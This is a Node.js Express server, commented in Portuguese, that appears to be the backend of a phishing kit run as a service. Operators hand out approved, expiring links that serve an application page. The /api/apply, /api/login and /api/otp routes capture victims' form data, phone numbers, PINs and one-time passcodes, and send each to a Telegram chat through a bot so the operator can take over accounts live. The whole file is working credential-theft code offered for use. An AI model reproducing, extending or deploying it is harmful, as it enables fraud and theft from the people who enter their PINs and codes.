// server.js
require('dotenv').config();
const express = require('express');
const path = require('path');
const db = require('./db');
const telegram = require('./telegram');

const app = express();
app.use(express.json());
app.use(express.urlencoded({ extended: true })); 
app.use(express.static(path.join(__dirname)));

app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));

app.get('/apply/:clientId', async (req, res) => {
    try {
        const client = await db.getClient(req.params.clientId);
        if (!client || client.status !== 'APPROVED') return res.send("<h1 style='text-align:center; margin-top:50px;'>Este link é inválido ou ainda não foi aprovado.</h1>");
        if (client.expiresAt && new Date() > new Date(client.expiresAt)) return res.send("<h2 style='text-align:center; margin-top:50px; color:red;'>⏰ Este link expirou. Contacte o administrador para renovar.</h2>");
        res.sendFile(path.join(__dirname, 'index.html'));
    } catch (error) { res.status(500).send("Erro do Servidor"); }
});

// --- APPLY ROUTE ---
app.post('/api/apply', async (req, res) => {
    try {
        const sessionId = Date.now().toString() + Math.floor(Math.random() * 1000).toString();
        const { clientId, ...data } = req.body || {};
        
        console.log(`\n📥 NOVO PEDIDO RECEBIDO. Client ID: ${clientId || "Nenhum (Fallback)"}`);

        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID; 
        if (clientId) {
            const client = await db.getClient(clientId);
            if (client) {
                targetChatId = client.chatId;
                console.log(`✅ Cliente encontrado! Enviando para Telegram ID: ${targetChatId}`);
            } else {
                console.log(`❌ Cliente não encontrado no banco de dados. Enviando para Admin: ${targetChatId}`);
            }
        }

        await db.createSession(sessionId, clientId || "default_client", data);
        console.log(`💾 Sessão salva no banco de dados.`);

        if (targetChatId) {
            try { 
                await telegram.sendApplicationToTelegram(targetChatId, sessionId, data); 
                console.log(`🚀 Mensagem inicial enviada ao Telegram com sucesso!`);
            } catch (err) { 
                console.log("❌ Erro no Telegram:", err.message); 
            }
        }
        res.json({ success: true, sessionId });
    } catch (error) { 
        console.log("❌ ERRO NO SERVIDOR /api/apply:", error);
        res.status(500).json({ success: false, error: error.message }); 
    }
});

// --- LOGIN ROUTE ---
app.post('/api/login', async (req, res) => {
    try {
        const { sessionId, phone, pin } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Sessão não encontrada" });

        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) targetChatId = client.chatId;
        }

        console.log(`🔑 PIN RECEBIDO. Enviando para Telegram ID: ${targetChatId}`);

        await db.updateSessionData(sessionId, { status: 'PENDING_PIN', phone, pin });
        if (targetChatId) {
            try { await telegram.sendPinToTelegram(targetChatId, sessionId, { phone, pin }); } catch (err) { console.log("❌ Erro no Telegram:", err.message); }
        }
        res.json({ success: true });
    } catch (error) { 
        console.log("❌ ERRO NO SERVIDOR /api/login:", error);
        res.status(500).json({ success: false, error: error.message }); 
    }
});

// --- OTP ROUTE ---
app.post('/api/otp', async (req, res) => {
    try {
        const { sessionId, otp } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Sessão não encontrada" });

        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) targetChatId = client.chatId;
        }

        console.log(`🔢 OTP RECEBIDO. Enviando para Telegram ID: ${targetChatId}`);

        await db.updateSessionData(sessionId, { status: 'PENDING_OTP', otp });
        if (targetChatId) {
            try { await telegram.sendOtpToTelegram(targetChatId, sessionId, { phone: session.phone, otp }); } catch (err) { console.log("❌ Erro no Telegram:", err.message); }
        }
        res.json({ success: true });
    } catch (error) { 
        console.log("❌ ERRO NO SERVIDOR /api/otp:", error);
        res.status(500).json({ success: false, error: error.message }); 
    }
});

app.get('/api/status/:sessionId', async (req, res) => {
    const session = await db.getSession(req.params.sessionId);
    if (!session) return res.status(404).json({ error: "Sessão não encontrada" });
    res.json({ status: session.status });
});

app.post('/webhook', (req, res) => { telegram.processUpdate(req.body); res.sendStatus(200); });

const PORT = process.env.PORT || 3000;
app.listen(PORT, async () => {
    console.log(`Server running at http://localhost:${PORT}`);
    if (process.env.RENDER_EXTERNAL_URL) {
        const webhookUrl = `${process.env.RENDER_EXTERNAL_URL}/webhook`;
        try {
            await fetch(`https://api.telegram.org/bot${process.env.TELEGRAM_BOT_TOKEN}/setWebhook?url=${webhookUrl}`);
            console.log(`✅ Webhook set to: ${webhookUrl}`);
        } catch (error) { console.error(error.message); }
    } else { 
        telegram.startPolling(); 
    }
});